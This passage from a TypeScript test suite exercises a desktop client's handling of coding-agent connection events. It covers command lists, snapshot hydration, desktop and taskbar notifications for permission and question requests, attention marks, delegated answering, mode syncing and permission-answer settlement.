      { ...SIMPLIFY, skill: true },
    ]
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: read,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual(read)

    // A path alone changing is a change too.
    const moved = [
      { ...REVIEW, skill: true, skill_path: "/q/review/SKILL.md" },
      { ...SIMPLIFY, skill: true },
    ]
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: moved,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual(moved)

    // The same marks again, spelled with the absent keys explicit, are not.
    const kept = h.store!.getConnection(TAB)!.availableCommands
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [
        { ...REVIEW, skill: true, skill_path: "/q/review/SKILL.md" },
        { ...SIMPLIFY, skill: true, skill_path: null },
      ],
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toBe(kept)
  })

  it("files the list a snapshot carries, which is the only copy after a refresh", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [REVIEW],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      connection_id: "spawned-conn",
      conversation_id: null,
      folder_id: null,
      status: "connected",
      external_id: null,
      live_message: null,
      active_tool_calls: [],
      pending_permission: null,
      pending_question: null,
      pending_user_message: null,
      active_delegations: [],
      feedback: [],
      feedback_tool_available: false,
      modes: null,
      current_mode: null,
      config_options: null,
      prompt_capabilities: null,
      usage: null,
      fork_supported: false,
      available_commands: [REVIEW],
      selectors_ready: false,
      config_stale: false,
      config_stale_kind: null,
      event_seq: 5,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([REVIEW])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [REVIEW]
    )
  })

  it("files the list a stale snapshot fills in, when the connection had none", async () => {
    const handlers = await connectOwner()
    // A later event moves the cursor past the snapshot's seq, so the hydrate
    // takes the stale branch, which still fills a list the connection lacks.
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 10,
      size: 100,
    })
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [INIT],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([INIT])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [INIT]
    )

    // A stale snapshot never replaces a list the connection already has.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [REVIEW],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([INIT])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
  })
})

describe("taskbar / Dock attention rides along with every desktop alert", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    h.notifyDesktop.mockClear()
    h.requestWindowAttention.mockClear()
    return latestAttachHandlers()
  }

  function startTurn(handlers: AttachHandlers, seq: number) {
    emitAcpEvent(handlers, {
      seq,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
  }

  it("asks when the agent needs a permission", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-1",
      tool_call: { kind: "execute", status: "pending", toolCallId: "call_1" },
      options: [],
    })

    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("permission_request")
  })

  it("asks when the agent asks the user a question", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-1",
      questions: [],
    })

    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("question_request")
  })

  it("treats a plan approval as the permission request it is — banner included", async () => {
    // Grok's `exit_plan_mode` blocks the agent on the user exactly like a
    // permission prompt (which is how Claude Code's ExitPlanMode arrives), and
    // used to raise no OS notification at all.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "plan_approval_request",
      approval_id: "ap-1",
      tool_call_id: "call_plan",
      plan_markdown: "# Plan\n\n1. Do the thing",
    })

    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("permission_request")
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "permission_request",
      expect.objectContaining({
        body: expect.stringContaining("notificationPlanApproval"),
      })
    )
    // The plan is the agent's own prose and never reaches the notification.
    expect(JSON.stringify(h.notifyDesktop.mock.calls)).not.toContain(
      "Do the thing"
    )
    expect(h.tCalls).toContainEqual([
      "notificationPlanApproval",
      { agent: "Claude Code" },
    ])
  })

  it("asks once a turn finishes, and not for one the user cancelled", async () => {
    const handlers = await connectOwner()
    startTurn(handlers, 1)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "cancelled",
      mark_awaiting_reply: false,
    })
    expect(h.requestWindowAttention).not.toHaveBeenCalled()

    startTurn(handlers, 3)
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("turn_complete")
  })

  it("asks as an error for a turn that ended on a typed failure", async () => {
    const handlers = await connectOwner()
    startTurn(handlers, 1)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      // The shape the AIR session-failure tests above use.
      record: {
        id: "t1:error",
        revision: 1,
        category: "connection",
        severity: "error",
        title: "The connection to Claude was lost.",
        actions: ["new_session"],
      },
    } as unknown as EventEnvelope)
    h.requestWindowAttention.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })

    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("error")
  })

  it("asks when the session breaks", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty_protocol",
      terminal: false,
    })

    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("error")
  })

  it("asks when background tasks settle", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      outstanding: 0,
      settled: [{ task_id: "agent1", status: "completed" }],
      watermark: 1,
    } as unknown as EventEnvelope)

    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("background_task")
  })

  it("stays quiet for history replayed after a reconnect", async () => {
    // A prompt answered ten minutes ago must not flash the taskbar now.
    const handlers = await connectOwner()
    act(() => {
      handlers.onReplay(
        [
          {
            seq: 1,
            connection_id: "spawned-conn",
            type: "permission_request",
            request_id: "req-old",
            tool_call: { kind: "execute", toolCallId: "call_old" },
            options: [],
          } as EventEnvelope,
          {
            seq: 2,
            connection_id: "spawned-conn",
            type: "plan_approval_request",
            approval_id: "ap-old",
            tool_call_id: "call_plan_old",
            plan_markdown: "old plan",
          } as EventEnvelope,
        ],
        2
      )
    })
    expect(h.requestWindowAttention).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()

    // Live events after the replay ask normally again.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-live",
      questions: [],
    })
    expect(h.requestWindowAttention).toHaveBeenCalledWith("question_request")
  })
})

describe("hasPrompted: whether a turn has run on the connection", () => {
  // A new conversation's draft: an owner spawn with no session to resume.
  async function connectDraft(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    return latestAttachHandlers()
  }

  const hasPrompted = () => h.store!.getConnection(TAB)!.hasPrompted

  it("stays false through start-up output and latches at the first turn", async () => {
    const handlers = await connectDraft()
    expect(hasPrompted()).toBe(false)

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    // What codex-acp sends for a codeg-mcp that could not start, while the
    // conversation still shows its welcome screen. Not a turn.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "mcp_startup.codeg-mcp.1",
      title: "mcp__codeg-mcp__startup",
      kind: "other",
      status: "failed",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    expect(hasPrompted()).toBe(false)

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(hasPrompted()).toBe(true)

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(hasPrompted()).toBe(true)
  })

  it("adopts a turn a snapshot reports and never unlearns it", async () => {
    const handlers = await connectDraft()

    // A client attaching to a connection whose first prompt already ran.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: true,
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, { event_seq: 5 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)

    // Neither an older snapshot (the stale branch) nor a newer one that says
    // otherwise takes it back: a turn that ran stays run.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: false,
      eventSeq: 3,
    })
    hydrateSnapshot(handlers, { event_seq: 3 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: false,
      eventSeq: 9,
    })
    hydrateSnapshot(handlers, { event_seq: 9 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)
  })

  it("adopts a turn even from a snapshot older than the events applied", async () => {
    const handlers = await connectDraft()
    for (const seq of [1, 2, 3, 4]) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
    }
    expect(hasPrompted()).toBe(false)

    // Stale by event_seq, so its current-state fields are ignored — but a turn
    // it saw has run all the same.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: true,
      eventSeq: 2,
    })
    hydrateSnapshot(handlers, { event_seq: 2 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)
    expect(h.store!.getConnection(TAB)!.lastAppliedSeq).toBe(4)
  })

  it("starts over for a new connection on the same tab", async () => {
    const handlers = await connectDraft()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(hasPrompted()).toBe(true)

    // The agent is restarted under the same tab: its first turn is still ahead.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    h.acpConnect.mockResolvedValue("respawned-conn")
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    expect(h.store!.getConnection(TAB)!.connectionId).toBe("respawned-conn")
    expect(hasPrompted()).toBe(false)
  })
})

describe("AcpConnectionsProvider conversation attention index", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const index = () => h.store!.getAttention()

  it("marks the conversation a question is holding open", async () => {
    const handlers = await connectOwner()
    expect(index().size).toBe(0)

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-1",
      questions: [
        {
          id: "q",
          question: "Which DB?",
          header: "DB",
          multi_select: false,
          options: [],
        },
      ],
    })
    expect(index().get(42)).toBe("question")
  })

  it("clears the mark when the question is answered", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-1",
      questions: [
        {
          id: "q",
          question: "Which DB?",
          header: "DB",
          multi_select: false,
          options: [],
        },
      ],
    })
    expect(index().get(42)).toBe("question")

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "question_resolved",
      question_id: "q-1",
    })
    expect(index().size).toBe(0)
  })

  it("marks a permission request too, not only a question", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-1",
      tool_call: {},
      options: [],
    })
    expect(index().get(42)).toBe("permission")
  })

  it("never marks a connection that serves no conversation row", async () => {
    // A draft's first turn has no row the sidebar lists, so there is nothing to
    // mark even though the agent really is blocked.
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-1",
      questions: [
        {
          id: "q",
          question: "Which DB?",
          header: "DB",
          multi_select: false,
          options: [],
        },
      ],
    })
    expect(index().size).toBe(0)
  })

  it("wakes whole-list subscribers only when the marks change", async () => {
    const handlers = await connectOwner()
    const woke = vi.fn()
    const off = h.store!.subscribeAttention(woke)

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-1",
      questions: [
        {
          id: "q",
          question: "Which DB?",
          header: "DB",
          multi_select: false,
          options: [],
        },
      ],
    })
    expect(woke).toHaveBeenCalledTimes(1)

    // Prose streaming moves no prompt: the sidebar must not re-render per token.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "thinking…",
    } as unknown as EventEnvelope)
    expect(woke).toHaveBeenCalledTimes(1)

    off()
  })

  it("marks the PARENT conversation when its delegated sub-agent asks", async () => {
    // The user answers a sub-agent's prompt from the parent's delegation card,
    // so the parent's row is the one waiting on them.
    await connectOwner()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "child-conn",
        parentConnectionId: "spawned-conn",
        parentToolUseId: "tool-1",
        agentType: "claude_code",
        hydrate: false,
      })
    })
    const child = latestAttachHandlers()
    emitAcpEvent(child, {
      seq: 1,
      connection_id: "child-conn",
      type: "permission_request",
      request_id: "req-child",
      tool_call: {},
      options: [],
    })
    expect(index().get(42)).toBe("permission")

    emitAcpEvent(child, {
      seq: 2,
      connection_id: "child-conn",
      type: "permission_resolved",
      request_id: "req-child",
    } as unknown as EventEnvelope)
    expect(index().size).toBe(0)
  })

  for (const order of ["tab first", "transcript viewer first"] as const) {
    it(`keeps the parent's mark when a transcript viewer shares its connection (${order})`, async () => {
      // A work-task transcript dialog attaches as a self-parented child under
      // the SAME connection id as the tab; a real sub-agent's walk up must
      // still land on the tab's row, whichever entry was added last.
      const attachViewer = () =>
        act(() => {
          h.actions!.attachDelegationChild({
            connectionId: "spawned-conn",
            parentConnectionId: "spawned-conn",
            parentToolUseId: "",
            agentType: "claude_code",
            hydrate: false,
          })
        })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      if (order === "transcript viewer first") attachViewer()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })
      if (order === "tab first") attachViewer()

      act(() => {
        h.actions!.attachDelegationChild({
          connectionId: "child-conn",
          parentConnectionId: "spawned-conn",
          parentToolUseId: "tool-1",
          agentType: "claude_code",
          hydrate: false,
        })
      })
      emitAcpEvent(latestAttachHandlers(), {
        seq: 1,
        connection_id: "child-conn",
        type: "permission_request",
        request_id: "req-child",
        tool_call: {},
        options: [],
      })
      expect(index().get(42)).toBe("permission")
    })
  }

  it("drops the mark once the connection holding the prompt is gone", async () => {
    // Leaving a turn clears question and plan cards, but a permission survives
    // the settle to `disconnected`; a dead prompt must not keep the row marked.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-1",
      tool_call: {},
      options: [],
    })
    expect(index().get(42)).toBe("permission")

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "disconnected",
    })
    expect(h.store!.getConnection(TAB)?.pendingPermission).not.toBeNull()
    expect(index().size).toBe(0)
  })

  it("does not revive a dead tab's mark through its transcript viewer", async () => {
    // The tab and the task's transcript dialog share one connection, so both
    // hold the permission. The liveness settle flips only the tab (it skips
    // delegation children); the viewer's retained copy must not re-mark it.
    const tab = await connectOwner()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "spawned-conn",
        parentConnectionId: "spawned-conn",
        parentToolUseId: "",
        agentType: "claude_code",
        hydrate: false,
      })
    })
    const viewer = latestAttachHandlers()
    const permission: EventEnvelope = {
      seq: 1,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-1",
      tool_call: {},
      options: [],
    }
    emitAcpEvent(tab, permission)
    emitAcpEvent(viewer, permission)
    expect(index().get(42)).toBe("permission")

    emitAcpEvent(tab, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "disconnected",
    })
    expect(h.store!.getConnection(TAB)?.status).toBe("disconnected")
    expect(
      h.store!.getConnection("spawned-conn")?.pendingPermission
    ).not.toBeNull()
    expect(index().size).toBe(0)
  })

  it("leaves a self-parented work-task viewer unmarked (and does not spin)", async () => {
    // A work-task transcript viewer attaches as a child whose parent is
    // itself: there is no parent row to attribute the prompt to.
    await mountProvider()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "task-conn-1",
        parentConnectionId: "task-conn-1",
        parentToolUseId: "work-task-9",
        agentType: "claude_code",
        hydrate: false,
      })
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "task-conn-1",
      type: "permission_request",
      request_id: "req-task",
      tool_call: {},
      options: [],
    })
    expect(h.store!.getConnection("task-conn-1")?.pendingPermission).not.toBe(
      null
    )
    expect(index().size).toBe(0)
  })
})

describe("a dispatching assistant answers for the owner (personal agent 7.3.1)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  async function delegated(): Promise<AttachHandlers> {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "ask_delegate",
      delegate: { bot_id: 3, questions: true, plans: true },
    })
    h.notifyDesktop.mockClear()
    h.requestWindowAttention.mockClear()
    return handlers
  }

  it("holds back a question and a plan approval the assistant answers, not a command's permission", async () => {
    const handlers = await delegated()
    expect(h.store!.getConnection(TAB)!.askDelegate).toEqual({
      bot_id: 3,
      questions: true,
      plans: true,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-1",
      questions: [],
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-plan",
      tool_call: { kind: "switch_mode", toolCallId: "call_plan" },
      options: [
        { option_id: "exit-plan-default", name: "Yes", kind: "allow_once" },
        { option_id: "reject", name: "No", kind: "reject_once" },
      ],
    })
    // The card still shows: only the notification waits.
    expect(h.store!.getConnection(TAB)!.pendingAskQuestion?.question_id).toBe(
      "q-1"
    )
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    expect(h.requestWindowAttention).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-cmd",
      tool_call: { kind: "execute", toolCallId: "call_cmd" },
      options: [{ option_id: "allow", name: "Allow", kind: "allow_once" }],
    })
    expect(h.requestWindowAttention).toHaveBeenCalledWith("permission_request")
  })

  it("notifies a question asking for a secret at once", async () => {
    const handlers = await delegated()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "question_request",
      question_id: "q-secret",
      questions: [
        {
          id: "k",
          question: "API key?",
          header: "",
          multi_select: false,
          options: [],
          is_secret: true,
        },
      ],
    })
    expect(h.requestWindowAttention).toHaveBeenCalledWith("question_request")
  })

  it("leaves a forwarded one to the assistant's own notification", async () => {
    const handlers = await delegated()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "ask_forwarded",
      request_id: "q-1",
      kind: "question",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "ask_forwarded",
      request_id: "ap-1",
      kind: "plan",
    })
    // The backend tells the owner under the assistant's name (1.13).
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    expect(h.requestWindowAttention).not.toHaveBeenCalled()
  })

  it("notifies as always once nobody answers for the owner", async () => {
    const handlers = await delegated()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "ask_delegate",
      delegate: null,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "plan_approval_request",
      approval_id: "ap-1",
      tool_call_id: "call_plan",
      plan_markdown: "# Plan",
    })
    expect(h.requestWindowAttention).toHaveBeenCalledWith("permission_request")
  })
})

describe("modesFollowingModeOption (#1309)", () => {
  const modes = {
    current_mode_id: "default",
    available_modes: ["default", "auto_edit", "yolo"].map((id) => ({
      id,
      name: id,
      description: null,
    })),
  }
  const select = (id: string, category: string | null, value: string) => ({
    id,
    name: id,
    category,
    kind: {
      type: "select" as const,
      current_value: value,
      options: [],
      groups: [],
    },
  })

  it("moves the session mode to the mode selector's value", () => {
    expect(
      modesFollowingModeOption(modes, [select("mode", "mode", "yolo")])
        ?.current_mode_id
    ).toBe("yolo")
  })

  it("leaves modes alone for a mode-category value that is no mode", () => {
    expect(
      modesFollowingModeOption(modes, [
        select("reasoning_effort", "mode", "high"),
      ])
    ).toBe(modes)
    expect(
      modesFollowingModeOption(modes, [select("mode", "mode", "default")])
    ).toBe(modes)
    expect(
      modesFollowingModeOption(null, [select("mode", "mode", "yolo")])
    ).toBeNull()
  })
})

describe("modeOptionsPointedAt (#1309)", () => {
  const listing = (id: string, current: string, values: string[]) => ({
    id,
    name: id,
    category: "mode",
    kind: {
      type: "select" as const,
      current_value: current,
      options: values.map((value) => ({ value, name: value })),
      groups: [],
    },
  })

  it("points the mode selector at a mode it lists, and nothing else", () => {
    const options = [
      listing("mode", "default", ["default", "yolo"]),
      listing("reasoning_effort", "high", ["low", "high"]),
    ]
    const next = modeOptionsPointedAt(options, "yolo")
    expect(
      next.map((o) => (o.kind.type === "select" ? o.kind.current_value : null))
    ).toEqual(["yolo", "high"])
    expect(next[1]).toBe(options[1])
    expect(modeOptionsPointedAt(options, "default")).toBe(options)
    expect(modeOptionsPointedAt(options, "plan")).toBe(options)
  })
})

describe("AcpConnectionsProvider permission answer settlement", () => {
  async function connectWithPermission() {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-1",
      tool_call: {},
      options: [],
    })
    expect(h.store!.getConnection(TAB)?.pendingPermission?.request_id).toBe(
      "req-1"
    )
  }

  it("clears the card once the answer took effect", async () => {
    await connectWithPermission()
    vi.mocked(acpRespondPermission).mockResolvedValueOnce(undefined)
    await act(async () => {
      await h.actions!.respondPermission(TAB, "req-1", "allow-once")
    })
    expect(vi.mocked(acpRespondPermission)).toHaveBeenLastCalledWith(
      "spawned-conn",
      "req-1",
      "allow-once"
    )
    expect(h.store!.getConnection(TAB)?.pendingPermission).toBeNull()
    expect(h.toastWarning).not.toHaveBeenCalled()
  })

  it("keeps the card and says why when the answer was refused", async () => {
    await connectWithPermission()
    vi.mocked(acpRespondPermission).mockRejectedValueOnce(
      new PermissionAnswerRefusedError("an extension is still deciding")
    )
    const error = vi.spyOn(console, "error").mockImplementation(() => {})
    let thrown: unknown
    await act(async () => {
      try {
        await h.actions!.respondPermission(TAB, "req-1", "allow-once")
      } catch (e) {
        thrown = e
      }
    })
    error.mockRestore()
    expect(thrown).toBeInstanceOf(PermissionAnswerRefusedError)
    expect(h.store!.getConnection(TAB)?.pendingPermission?.request_id).toBe(
      "req-1"
    )
    expect(h.toastWarning).toHaveBeenCalledWith(
      "§permission.answerRefused",
      expect.objectContaining({
        description: "an extension is still deciding",
      })
    )
  })

  it("keeps the card on any other failure, as before", async () => {
    await connectWithPermission()
    vi.mocked(acpRespondPermission).mockRejectedValueOnce(
      "connection not found: spawned-conn"
    )
    const error = vi.spyOn(console, "error").mockImplementation(() => {})
    await act(async () => {
      await h
        .actions!.respondPermission(TAB, "req-1", "allow-once")
        .catch(() => {})
    })
    error.mockRestore()
    expect(h.store!.getConnection(TAB)?.pendingPermission?.request_id).toBe(
      "req-1"
    )
    expect(h.toastWarning).not.toHaveBeenCalled()
  })
})
